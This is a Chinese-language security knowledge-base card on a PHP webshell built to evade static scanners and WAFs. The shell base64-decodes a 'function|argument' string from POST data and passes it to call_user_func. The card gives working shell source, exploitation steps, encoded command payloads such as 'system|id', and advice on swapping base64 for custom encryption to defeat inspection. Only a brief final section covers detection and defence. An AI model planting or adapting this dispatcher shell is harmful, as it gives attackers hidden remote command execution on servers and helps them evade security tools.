---
id: web-php-rce-webshell-post-delivered-encoded-callable-payload
title: PHP WebShell 免杀：请求后传自定义编码载荷——explode('|', base64_decode($x)) 解出函数名与参数再 call_user_func 分发，马体无敏感词
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-post-delivered-encoded-callable-dispatcher
tags:
- php
- webshell
- av-bypass
- waf-bypass
- base64
- call-user-func
- post-payload
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T14:40:39+08:00'
  notes: 已对照原文 0x9 无字符特征马第 3 段核对：explode('|',base64_decode($x)) 再 call_user_func 分发的 PoC 与原文一致；载荷 base64 编码已验算（system|id -> c3lzdGVtfGlk，assert|phpinfo(); -> YXNzZXJ0fHBocGluZm8oKTs=）；原文总结段「自定义加密 POST 后传」对应卡内变体；与 assert-oneshell 请求级 WAF 绕过、custom-encoding 等卡机制不同，非重复。
url: /docs/web/php/rce/web-php-rce-webshell-post-delivered-encoded-callable-payload/
draft: false
kb_aliases:
- 参数后传免杀
- 加密传参 webshell
- base64 传函数名
- 自定义编码 payload webshell
---

## 一句话结论

马体里不出现任何 PHP 代码关键字，只保留解码与分发逻辑：`$decrpt = $_POST['x']; $arrs = explode("|", $decrpt)[1]; $arrs = explode("|", base64_decode($arrs)); call_user_func($arrs[0],$arrs[1]);` —— 要执行的函数名与参数以 `函数名|参数` 形式 base64 编码后放在 POST 数据里（可控部分在 `|` 第二段），服务端解码得到 callable 与实参再 `call_user_func` 调用；静态扫描看不到敏感字符串，作者认为对安全狗/D盾/河马等软 WAF 几乎失效，进一步可把 base64 换成自定义加密脚本、由马解密后再分发。

## 原理

- **静态查杀的盲区**：文件查杀只读 webshell 文本，匹配 eval/assert/system 等关键字及其组合；把「要执行的代码」从文件移到请求数据里后，文件只剩 `explode`/`base64_decode`/`call_user_func` 这类正常函数名，关键字特征消失。
- **数据格式**：POST 参数 `x` 形如 `任意前缀|base64(函数名|参数)`；`explode("|", $decrpt)[1]` 取第二段，`base64_decode` 后再 `explode("|")` 拆成 `$arrs[0]`（callable）与 `$arrs[1]`（argument），最后 `call_user_func($arrs[0], $arrs[1])` 调用。
- **为什么可执行**：`call_user_func('assert', 'phpinfo();')` 在 PHP 5/7.0 下让 assert 对字符串求值执行任意 PHP 代码；`call_user_func('system', 'id')` 等真函数更不受 assert 版本限制（但受 `disable_functions` 约束）。
- **为什么能过请求侧软 WAF**：WAF 看到的请求体是 base64 密文，缺少 `<?php`、eval、system 等明文特征；作者建议再对 POST 数据做「自定义脚本加密 + 马解密」——加密算法只有攻击者与马知道，WAF 规则无从匹配。
- 与「请求级 WAF 绕过」卡的区别：本模式马体本身也没有解析代码，是「分发器 + 加密载荷」；参数名、函数名、实参都可动态变。

## 触发条件

- 已能落地 PHP webshell（上传/写文件/包含等），或能注入一段 PHP 代码。
- 查杀以静态文本匹配为主、不解密自定义协议；WAF 对请求体未做通用 base64 解码后再检测。
- `call_user_func` 未被 `disable_functions` 禁用；若用 assert 则需 PHP ≤7.0 / `zend.assertions=1`。

## 利用步骤

1. 构造并落地分发器马体：
   ```php
   <?php
   $decrpt = $_POST['x'];
   $arrs = explode("|", $decrpt)[1];
   $arrs = explode("|", base64_decode($arrs));
   call_user_func($arrs[0],$arrs[1]);
   ?>
   ```
2. 本地构造载荷：`base64_encode('system|id')` = `c3lzdGVtfGlk`（assert 版：`base64_encode('assert|phpinfo();')` = `YXNzZXJ0fHBocGluZm8oKTs=`）。
3. 请求 POST `x=任意前缀|c3lzdGVtfGlk` 执行命令；或换 assert 载荷验证。
4. 如需更强免杀：把 base64 换成自写加密（XOR/AES 等），马内加入对应解密函数，客户端脚本（菜刀/蚁剑自定义编码器）同步加密。

## PoC

```php
<?php
$decrpt = $_POST['x'];
$arrs = explode("|", $decrpt)[1];
$arrs = explode("|", base64_decode($arrs));
call_user_func($arrs[0],$arrs[1]);
?>
```

```text
POST /shell.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

x=0|c3lzdGVtfGlk          # base64_decode -> "system|id" -> call_user_func('system','id')

# 或 assert 版（PHP <=7.0）:
x=0|YXNzZXJ0fHBocGluZm8oKTs=   # base64_decode -> "assert|phpinfo();"
```

## 变体与关联

- 变体：外层加密换成自定义脚本/算法（XOR、AES、gzip 等），马体实现解密后再分发，请求流量无任何明文特征——这与蚁剑/冰蝎类自定义编码器思路一致。
- 变体：函数名与参数可来自不同输入源（POST 数组、文件内容、Cookie、Header），或函数名再经字符串变形拼出。
- 关联：[[web-php-rce-assert-oneshell-request-waf-callback-base64-bypass]]（请求级 WAF 绕过：函数名拆分 + 嵌套 call_user_func + base64 代码）、[[web-php-rce-webshell-xor-encoded-function-name]]、[[web-php-rce-godzilla-default-php-xor-base64-encoder-defender-bypass]]、[[web-php-rce-webshell-session-token-xor-csrf-header]]。
- 边界：查杀器若对文件做行为/污点分析仍可能报（call_user_func + 超全局）；`disable_functions` 禁 call_user_func 或目标函数时需换函数；WAF 若对 base64 解码后再检、或部署了动态引擎则效果下降；作者未给出对各个杀软的实际测试截图。

## 检测与防御

- 检测：文件中出现 `explode`/`base64_decode` + `call_user_func` 的「解码后动态调用」组合且无业务语义；POST 参数为高熵/base64 串；请求对同一脚本反复递交不同载荷。
- 防御：查杀需结合请求行为与动态分析而非只看静态文本；WAF 对请求体中 base64/自定义编码做解码后再检测、识别 call_user_func 动态分发。
- 加固：`disable_functions` 禁用危险函数；上传目录不可执行；文件完整性监控与最小权限运行。
